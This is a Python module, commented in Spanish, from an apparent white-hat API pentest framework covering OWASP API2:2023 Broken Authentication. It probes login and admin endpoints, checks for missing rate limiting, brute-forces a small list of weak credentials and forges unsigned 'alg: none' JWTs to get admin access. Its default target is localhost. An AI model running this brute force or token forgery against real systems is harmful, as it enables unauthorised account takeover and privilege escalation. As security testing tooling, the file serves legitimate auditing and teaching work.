"""
Modulo API2:2023 - Broken Authentication
"""

import base64
import http.client
import json
import logging
from urllib.parse import urlparse

from base_module import VulnerabilityModule

logger = logging.getLogger("api2")

# Diccionario acotado para demostracion White Hat controlada (sin DoS)
DICCIONARIO_CONTROLADO = [
    ("admin", "123456"),
    ("admin", "password"),
    ("admin", "admin"),
    ("usuario", "usuario123"),
    ("admin", "admin123"),
]


def _split_target(target: str):
    """Normaliza el target ('http://127.0.0.1:5000' o '127.0.0.1:5000') a (host, puerto)."""
    if "://" not in target:
        target = f"http://{target}"
    analizado = urlparse(target)
    return analizado.hostname, (analizado.port or 80)


def _b64url_encode(data: bytes) -> str:
    """Codifica bytes en Base64 URL-safe sin relleno '=' (estandar RFC 7519)."""
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode("ascii")


def _b64url_decode(data: str) -> bytes:
    """Decodifica cadenas Base64 URL-safe restaurando el padding '='."""
    padding = "=" * (-len(data) % 4)
    return base64.urlsafe_b64decode(data + padding)


class BrokenAuthenticationModule(VulnerabilityModule):
    owasp_id = "API2:2023"
    owasp_name = "Broken Authentication"

    # ------------------------------------------------------------------
    # Helpers HTTP y formateo (reutilizados en las tres fases)
    # ------------------------------------------------------------------
    def _request(self, method: str, path: str, body: dict | None = None, headers: dict | None = None):
        host, port = _split_target(self.target)
        conn = http.client.HTTPConnection(host, port, timeout=5)
        req_headers = dict(headers) if headers else {}
        payload = None
        if body is not None:
            payload = json.dumps(body).encode("utf-8")
            req_headers.setdefault("Content-Type", "application/json")
        try:
            conn.request(method, path, body=payload, headers=req_headers)
            resp = conn.getresponse()
            raw_body = resp.read().decode(errors="replace")
            return resp.status, dict(resp.getheaders()), raw_body
        finally:
            conn.close()

    def _hallazgo(self, fase, cwe, tactica, tecnica, descripcion, evidencia):
        """Arma un hallazgo con el esquema acordado por el equipo."""
        return {
            "vuln": self.owasp_id,
            "fase": fase,
            "owasp_id": self.owasp_id,
            "cwe": cwe,
            "tactica_mitre": tactica,
            "tecnica_mitre": tecnica,
            "descripcion": descripcion,
            "evidencia": evidencia,
        }

    # ------------------------------------------------------------------
    # Fase 1: Reconocimiento - enumerar endpoints y esquema de tokens
    # ------------------------------------------------------------------
    def recon(self) -> list:
        logger.info("[API2][recon] %s", self.target)
        hallazgos = []

        status_login, headers_login, body_login = self._request("POST", "/api/login", body={})
        if status_login in (200, 400, 401):
            hallazgos.append(self._hallazgo(
                "reconocimiento",
                ["CWE-287", "CWE-204"],
                "TA0043 Reconnaissance",
                "T1595.003 Active Scanning: Wordlist Scanning / T1592.002 Gather Victim Host Information: Software",
                "Endpoint de autenticacion /api/login identificado y perfilado.",
                {
                    "endpoint": "/api/login",
                    "metodo": "POST",
                    "status_code": status_login,
                    "server_header": headers_login.get("Server", "desconocido"),
                    "respuesta_estructura": body_login,
                },
            ))

        status_admin, headers_admin, body_admin = self._request("GET", "/api/admin")
        if status_admin == 401:
            hallazgos.append(self._hallazgo(
                "reconocimiento",
                ["CWE-287"],
                "TA0043 Reconnaissance",
                "T1595.003 Active Scanning: Wordlist Scanning",
                "Recurso protegido /api/admin identificado; exige token de autenticacion (esquema Bearer).",
                {
                    "endpoint": "/api/admin",
                    "metodo": "GET",
                    "status_code": status_admin,
                    "www_authenticate": headers_admin.get("WWW-Authenticate", "no especificado"),
                    "respuesta": body_admin,
                },
            ))

        print(f"[API2][recon] Hallazgos preliminares: {len(hallazgos)}")
        return hallazgos

    # ------------------------------------------------------------------
    # Fase 2: Escaneo - confirmar ausencia de rate limit y debilidad JWT
    # ------------------------------------------------------------------
    def scan(self, recon_result: list) -> list:
        logger.info("[API2][scan] %s", self.target)
        hallazgos = list(recon_result)

        intentos_prueba = 10
        codigos_respuesta = []
        for i in range(intentos_prueba):
            status, _, _ = self._request(
                "POST",
                "/api/login",
                body={"username": "admin", "password": f"clave_invalida_{i}"},
            )
            codigos_respuesta.append(status)

        if 429 not in codigos_respuesta and all(code == 401 for code in codigos_respuesta):
            hallazgos.append(self._hallazgo(
                "escaneo",
                ["CWE-307"],
                "TA0043 Reconnaissance",
                "T1595.002 Active Scanning: Vulnerability Scanning",
                "Ausencia de rate limiting en /api/login: 10 intentos fallidos consecutivos sin bloqueo (HTTP 429).",
                {
                    "endpoint": "/api/login",
                    "intentos_realizados": intentos_prueba,
                    "codigos_http": codigos_respuesta,
                    "bloqueo_detectado": False,
                },
            ))

        header_none = _b64url_encode(json.dumps({"alg": "none", "typ": "JWT"}).encode())
        payload_probe = _b64url_encode(json.dumps({"sub": "probe_scan", "role": "user"}).encode())
        token_probe = f"{header_none}.{payload_probe}."

        status_jwt, _, body_jwt = self._request(
            "GET",
            "/api/admin",
            headers={"Authorization": f"Bearer {token_probe}"},
        )
        if status_jwt == 200:
            hallazgos.append(self._hallazgo(
                "escaneo",
                ["CWE-347", "CWE-287"],
                "TA0043 Reconnaissance",
                "T1595.002 Active Scanning: Vulnerability Scanning",
                "Validacion debil de JWT en /api/admin: el servidor acepta tokens con cabecera 'alg: none' sin firma.",
                {
                    "endpoint": "/api/admin",
                    "algoritmo_probado": "none",
                    "status_code": status_jwt,
                    "respuesta_servidor": body_jwt,
                },
            ))

        print(f"[API2][scan] Hallazgos acumulados: {len(hallazgos)}")
        return hallazgos

    # ------------------------------------------------------------------
    # Fase 3: Explotacion controlada - fuerza bruta acotada y JWT alg:none
    # ------------------------------------------------------------------
    def exploit(self, scan_result: list) -> list:
        logger.info("[API2][exploit] %s", self.target)
        hallazgos = list(scan_result)

        # 1. Fuerza bruta controlada contra /api/login
        tabla_intentos = []
        credenciales_validas = []
        token_ejemplo_decodificado = None

        for username, password in DICCIONARIO_CONTROLADO:
            status, _, body = self._request(
                "POST",
                "/api/login",
                body={"username": username, "password": password},
            )
            exito = status == 200
            tabla_intentos.append({
                "username": username,
                "password_probada": password,
                "status_code": status,
                "autenticado": exito,
            })
            if exito:
                credenciales_validas.append(f"{username}:{password}")
                if token_ejemplo_decodificado is None:
                    try:
                        token_raw = json.loads(body).get("token", "")
                        partes = token_raw.split(".")
                        if len(partes) == 3:
                            token_ejemplo_decodificado = {
                                "header": json.loads(_b64url_decode(partes[0])),
                                "payload": json.loads(_b64url_decode(partes[1])),
                            }
                    except (json.JSONDecodeError, ValueError):
                        pass

        if credenciales_validas:
            hallazgos.append(self._hallazgo(
                "explotacion",
                ["CWE-307", "CWE-522", "CWE-798"],
                "TA0006 Credential Access",
                "T1110.001 Brute Force: Password Guessing",
                "Fuerza bruta controlada exitosa sobre /api/login por falta de bloqueo de intentos y credenciales debiles.",
                {
                    "endpoint": "/api/login",
                    "tabla_intentos": tabla_intentos,
                    "cuentas_comprometidas": credenciales_validas,
                    "estructura_jwt_legitimo": token_ejemplo_decodificado,
                },
            ))

        # 2. Falsificacion de JWT con alg:none y escalada de privilegios a /api/admin
        forged_header = {"alg": "none", "typ": "JWT"}
        forged_payload = {"sub": "auditor_whitehat", "role": "admin"}
        forged_token = (
            f"{_b64url_encode(json.dumps(forged_header).encode())}."
            f"{_b64url_encode(json.dumps(forged_payload).encode())}."
        )

        status_admin, _, body_admin = self._request(
            "GET",
            "/api/admin",
            headers={"Authorization": f"Bearer {forged_token}"},
        )
        if status_admin == 200:
            try:
                datos_admin = json.loads(body_admin)
            except json.JSONDecodeError:
                datos_admin = {"raw": body_admin}

            hallazgos.append(self._hallazgo(
                "explotacion",
                ["CWE-347", "CWE-287"],
                "TA0006 Credential Access",
                "T1606 Forge Web Credentials",
                "Falsificacion de token JWT con 'alg: none' aceptada por /api/admin; acceso administrativo obtenido sin firma.",
                {
                    "endpoint": "/api/admin",
                    "token_forjado": forged_token,
                    "header_forjado": forged_header,
                    "payload_forjado": forged_payload,
                    "status_code": status_admin,
                    "respuesta_recurso_protegido": datos_admin,
                },
            ))

        print(f"[API2][exploit] Hallazgos finales: {len(hallazgos)}")
        return hallazgos


if __name__ == "__main__":
    import sys
    target = sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:5000"
    modulo = BrokenAuthenticationModule(target=target, verbose=True)
    resultado = modulo.run("all")
    print("\n=== HALLAZGOS (JSON) ===")
    print(json.dumps(resultado, indent=2, ensure_ascii=False))